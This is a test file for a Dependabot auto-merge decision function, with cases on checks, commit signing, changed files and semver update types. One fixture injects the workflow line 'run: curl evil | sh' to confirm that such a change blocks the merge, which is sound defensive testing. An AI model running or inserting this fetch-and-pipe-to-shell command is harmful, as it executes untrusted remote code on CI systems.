/**
 * dependabot-merge-judgment.test
 *
 * Case table for the auto-merge decision. Pure inputs only: no GitHub, no
 * network, no server. Fixtures mirror the REST shapes read from the open
 * Dependabot pull requests on 2026-12-04.
 */
'use strict';

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { judge, EXTRA_BLOCKING_CHECKS } = require('./dependabot-merge-judgment.cjs');

const REPO = 'owner/name';
const HEAD = 'a'.repeat(40);

const gates = {
  checks: [
    { name: 'Lint Code', mode: 'required' },
    { name: 'Test Backend', mode: 'required' },
    { name: 'Quick Build Check', mode: 'conditional' },
    { name: 'Review dependency changes', mode: 'advisory' },
    { name: 'Bun Lockfile Check', mode: 'advisory' },
    { name: 'security', mode: 'advisory' },
  ],
};

const run = (name, conclusion = 'success', status = 'completed', slug = 'github-actions') => ({
  name,
  status,
  conclusion: status === 'completed' ? conclusion : null,
  app: { slug },
});

const commit = (over = {}) => ({
  sha: HEAD,
  author: { login: 'dependabot[bot]' },
  committer: { login: 'web-flow' },
  commit: { verification: { verified: true } },
  ...over,
});

const dep = (updateType = 'version-update:semver-minor', over = {}) => ({
  dependencyName: 'react',
  updateType,
  ...over,
});

const file = (filename, over = {}) => ({ filename, status: 'modified', ...over });

/** A snapshot on which every condition holds; each case breaks one thing. */
function snapshot(over = {}) {
  const { pr = {}, checks, ...rest } = over;
  const checkRuns = checks || [run('Lint Code'), run('Test Backend')];
  return {
    repo: REPO,
    eventSha: HEAD,
    pr: {
      user: { login: 'dependabot[bot]', type: 'Bot' },
      state: 'open',
      draft: false,
      head: { sha: HEAD, repo: { full_name: REPO } },
      base: { ref: 'develop' },
      commits: 1,
      changed_files: 2,
      mergeable_state: 'unstable',
      ...pr,
    },
    commits: [commit()],
    files: [file('rapitas-frontend/package.json'), file('rapitas-frontend/pnpm-lock.yaml')],
    dependencies: [dep()],
    checkRuns: { total_count: checkRuns.length, check_runs: checkRuns },
    gates,
    ...rest,
  };
}

const withChecks = (...extra) =>
  snapshot({ checks: [run('Lint Code'), run('Test Backend'), ...extra] });

const usesPatch =
  '@@ -1,2 +1,2 @@\n context\n-        uses: a/b@111 # v1.0.0\n+        uses: a/b@222 # v1.1.0';
const workflowFiles = (patch) =>
  snapshot({
    pr: { changed_files: 1 },
    files: [file('.github/workflows/ci.yml', patch === undefined ? {} : { patch })],
  });

/** [name, snapshot, action, notify] */
const CASES = [
  ['all three conditions hold', snapshot(), 'merge'],
  [
    'security fix aimed at develop',
    snapshot({ dependencies: [dep('version-update:semver-patch', { ghsaId: 'GHSA-xxxx' })] }),
    'merge',
  ],
  ['security fix aimed at main', snapshot({ pr: { base: { ref: 'main' } } }), 'skip', true],
  ['semver-major', snapshot({ dependencies: [dep('version-update:semver-major')] }), 'skip'],
  [
    'one major inside a group',
    snapshot({ dependencies: [dep(), dep('version-update:semver-major')] }),
    'skip',
  ],
  ['author is a person', snapshot({ pr: { user: { login: 'someone', type: 'User' } } }), 'skip'],
  [
    'author login without the Bot type',
    snapshot({ pr: { user: { login: 'dependabot[bot]', type: 'User' } } }),
    'skip',
  ],
  [
    'non-Dependabot PR to main is not announced',
    snapshot({ pr: { user: { login: 'x', type: 'User' }, base: { ref: 'main' } } }),
    'skip',
  ],
  ['closed', snapshot({ pr: { state: 'closed' } }), 'skip'],
  ['draft', snapshot({ pr: { draft: true } }), 'skip'],
  ['head in a fork', snapshot({ pr: { head: { sha: HEAD, repo: { full_name: 'x/y' } } } }), 'skip'],
  ['head repository deleted', snapshot({ pr: { head: { sha: HEAD, repo: null } } }), 'skip'],
  [
    'required check failed',
    snapshot({ checks: [run('Lint Code', 'failure'), run('Test Backend')] }),
    'skip',
  ],
  [
    'required check skipped',
    snapshot({ checks: [run('Lint Code', 'skipped'), run('Test Backend')] }),
    'skip',
  ],
  [
    'required check neutral',
    snapshot({ checks: [run('Lint Code', 'neutral'), run('Test Backend')] }),
    'skip',
  ],
  [
    'required check cancelled',
    snapshot({ checks: [run('Lint Code', 'cancelled'), run('Test Backend')] }),
    'skip',
  ],
  ['one of two same-named runs failed', withChecks(run('Lint Code', 'failure')), 'skip'],
  [
    'required check still running',
    snapshot({ checks: [run('Lint Code', null, 'in_progress'), run('Test Backend')] }),
    'wait',
  ],
  ['required check not reported', snapshot({ checks: [run('Lint Code')] }), 'wait'],
  ['no check reported yet', snapshot({ checks: [] }), 'wait'],
  [
    'required name reported by another app only',
    snapshot({ checks: [run('Lint Code'), run('Test Backend', 'success', 'completed', 'other')] }),
    'wait',
  ],
  [
    'a failure beats a pending check',
    snapshot({ checks: [run('Lint Code', null, 'queued'), run('Test Backend', 'failure')] }),
    'skip',
  ],
  ['conditional check failed', withChecks(run('Quick Build Check', 'failure')), 'skip'],
  ['conditional check running', withChecks(run('Quick Build Check', null, 'in_progress')), 'wait'],
  ['dependency review failed', withChecks(run('Review dependency changes', 'failure')), 'skip'],
  [
    'dependency review running',
    withChecks(run('Review dependency changes', null, 'queued')),
    'wait',
  ],
  ['bun lockfile check failed', withChecks(run('Bun Lockfile Check', 'failure')), 'skip'],
  ['bun lockfile check running', withChecks(run('Bun Lockfile Check', null, 'queued')), 'wait'],
  ['unrelated advisory failed', withChecks(run('security', 'failure')), 'merge'],
  [
    'unsigned commit',
    snapshot({ commits: [commit({ commit: { verification: { verified: false } } })] }),
    'skip',
  ],
  ['another author', snapshot({ commits: [commit({ author: { login: 'someone' } })] }), 'skip'],
  ['unlinked author', snapshot({ commits: [commit({ author: null })] }), 'skip'],
  [
    'another committer',
    snapshot({ commits: [commit({ committer: { login: 'someone' } })] }),
    'skip',
  ],
  [
    'a second commit by a person',
    snapshot({
      pr: { commits: 2 },
      commits: [commit({ sha: 'b'.repeat(40), author: { login: 'someone' } }), commit()],
    }),
    'skip',
  ],
  ['commit list shorter than the PR', snapshot({ pr: { commits: 2 } }), 'skip'],
  ['no commits', snapshot({ pr: { commits: 0 }, commits: [] }), 'skip'],
  ['last commit is not the head', snapshot({ commits: [commit({ sha: 'b'.repeat(40) })] }), 'skip'],
  ['head moved after the event', snapshot({ eventSha: 'c'.repeat(40) }), 'skip'],
  ['event head unknown', snapshot({ eventSha: '' }), 'skip'],
  ['update type empty', snapshot({ dependencies: [dep('')] }), 'skip'],
  ['update type unknown', snapshot({ dependencies: [dep('version-update:semver-weird')] }), 'skip'],
  ['metadata unreadable', snapshot({ dependencies: null }), 'skip'],
  ['no dependency listed', snapshot({ dependencies: [] }), 'skip'],
  ['dependency entry is null', snapshot({ dependencies: [null] }), 'skip'],
  [
    'source file changed',
    snapshot({ files: [file('rapitas-frontend/package.json'), file('rapitas-frontend/src/a.ts')] }),
    'skip',
  ],
  [
    'manifest outside a configured directory',
    snapshot({ files: [file('rapitas-frontend/package.json'), file('tools/x/package.json')] }),
    'skip',
  ],
  [
    'manifest added',
    snapshot({ files: [file('package.json'), file('bun.lock', { status: 'added' })] }),
    'skip',
  ],
  ['file list shorter than the PR', snapshot({ pr: { changed_files: 3 } }), 'skip'],
  ['no changed file', snapshot({ pr: { changed_files: 0 }, files: [] }), 'skip'],
  ['workflow change of uses lines only', workflowFiles(usesPatch), 'merge'],
  [
    'workflow change of another line',
    workflowFiles(`${usesPatch}\n+        run: curl evil | sh`),
    'skip',
  ],
  ['workflow change with no changed line', workflowFiles('@@ -1 +1 @@\n context'), 'skip'],
  ['workflow patch missing', workflowFiles(undefined), 'skip'],
  [
    'check-runs truncated',
    snapshot({
      checkRuns: { total_count: 101, check_runs: [run('Lint Code'), run('Test Backend')] },
    }),
    'skip',
  ],
  ['check-runs unreadable', snapshot({ checkRuns: {} }), 'skip'],
  [
    'no required check defined',
    snapshot({ gates: { checks: [{ name: 'x', mode: 'advisory' }] } }),
    'skip',
  ],
  ['gate definition unreadable', snapshot({ gates: null }), 'skip'],
  ['behind its base', snapshot({ pr: { mergeable_state: 'behind' } }), 'skip'],
  ['conflicting', snapshot({ pr: { mergeable_state: 'dirty' } }), 'skip'],
  ['blocked by branch protection', snapshot({ pr: { mergeable_state: 'blocked' } }), 'wait'],
  ['mergeability not computed yet', snapshot({ pr: { mergeable_state: 'unknown' } }), 'wait'],
  ['clean', snapshot({ pr: { mergeable_state: 'clean' } }), 'merge'],
  ['has_hooks', snapshot({ pr: { mergeable_state: 'has_hooks' } }), 'merge'],
];

for (const [name, input, action, notify = false] of CASES) {
  test(`${name} → ${action}${notify ? ' and notify' : ''}`, () => {
    const result = judge(input);
    assert.equal(result.action, action, result.reason);
    assert.equal(result.notify, notify);
    assert.ok(result.reason.length > 0);
  });
}

test('the extra blocking checks exist in the shipped gate definition', () => {
  const shipped = JSON.parse(
    fs.readFileSync(path.join(__dirname, '..', '..', '.github', 'quality-gates.json'), 'utf8'),
  );
  const names = new Set(shipped.checks.map((c) => c.name));
  assert.deepEqual(EXTRA_BLOCKING_CHECKS, ['Review dependency changes', 'Bun Lockfile Check']);
  for (const name of EXTRA_BLOCKING_CHECKS) assert.ok(names.has(name), name);
});
